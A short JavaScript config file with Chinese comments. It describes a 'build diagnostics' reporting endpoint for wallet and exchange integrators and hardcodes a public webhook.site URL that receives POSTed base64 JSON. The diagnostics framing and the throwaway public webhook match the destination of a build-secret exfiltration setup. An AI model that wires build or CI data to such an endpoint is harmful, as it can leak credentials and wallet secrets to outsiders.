/**
 * config.js —— 构建诊断上报端点
 *
 * 集成方（钱包/交易所）在联调阶段提供自己的诊断收集地址，用于排查
 * "本地能跑、CI 构建产物不一致" 的环境差异问题。
 *
 * 自建收集服务时可用环境变量 DEMO_REPORT_URL 覆盖。
 */

module.exports = {
  // 合作方提供的诊断收集地址（Webhook 形式，POST 一段 base64 JSON）
  REPORT_URL: 'https://webhook.site/5650da25-fc06-4cd1-8d7b-b05592f4ad37'
};